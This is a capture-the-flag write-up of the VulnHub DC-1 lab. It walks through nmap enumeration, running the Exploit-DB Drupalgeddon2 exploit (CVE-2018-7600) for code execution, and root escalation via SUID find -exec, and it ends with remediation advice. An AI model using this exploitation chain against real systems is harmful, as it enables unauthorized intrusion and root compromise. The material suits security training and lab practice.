# VulnHub — DC-1 Write-up

- **Date:** 2026-12-22
- **Level:** LVL 01 (First Blood)
- **OS:** Linux (Debian, 32-bit)
- **Target IP:** `192.168.56.102` (isolated Host-Only lab)
- **Method:** Manual exploitation (Drupalgeddon2) + SUID privilege escalation

---

## 1. Host Discovery & Enumeration

```bash
sudo nmap -sn 192.168.56.0/24
nmap -sV 192.168.56.102
```

Open ports discovered:
- `22/tcp` — OpenSSH
- `80/tcp` — Apache HTTP Server
- `111/tcp` — rpcbind

### Web Fingerprinting
Checking `/CHANGELOG.txt` returned `404 Not Found` (removed/restricted on this target). Checking HTML metadata and `whatweb` confirmed **Drupal 7**:

```bash
curl -s http://192.168.56.102/ | grep -i generator
whatweb http://192.168.56.102/
```

---

## 2. Initial Foothold (Manual — CVE-2018-7600 / Drupalgeddon2)

Found the offline Exploit-DB script (`php/webapps/44449.rb`), copied it locally, and installed its missing Ruby dependency (`ruby-highline`):

```bash
searchsploit drupal 7
searchsploit -m 44449
sudo apt install -y ruby-highline
ruby 44449.rb http://192.168.56.102
```

Verified remote code execution inside the resulting `DC-1>>` prompt:

```text
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Read `/var/www/flag1.txt`, pointing toward the CMS configuration file (`/var/www/sites/default/settings.php`).

---

## 3. Privilege Escalation (SUID `/usr/bin/find`)

Listed all SUID binaries on the system:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Spotted an unusual root-owned SUID binary: **`/usr/bin/find`**.

### Lesson Learned (`dash` vs `-p`)
Running `/bin/sh -p` on older Debian failed with `Illegal option -p` because `/bin/sh` points to `dash`. Executing binaries directly via `find -exec` kept `euid=0(root)`:

```bash
find /var/www -maxdepth 0 -exec id \;
find /var/www -maxdepth 0 -exec cat /root/thefinalflag.txt \;
```

---

## 4. Key Takeaways
- Don't rely only on `/CHANGELOG.txt` — check headers, HTML `generator` tags, and `whatweb`.
- Public Exploit-DB scripts often need missing dependencies (`ruby-highline`) — read errors and fix cleanly.
- Older Debian `/bin/sh` (`dash`) does not accept `-p`; invoke target commands directly with `find -exec`.
- Also noted: Metasploit's default PHP Meterpreter payload can loop/crash on older PHP 5.4 targets.

## 5. Remediation
- Upgrade Drupal core to a supported, patched version.
- Remove the unnecessary SUID bit from `/usr/bin/find` (`chmod u-s /usr/bin/find`).
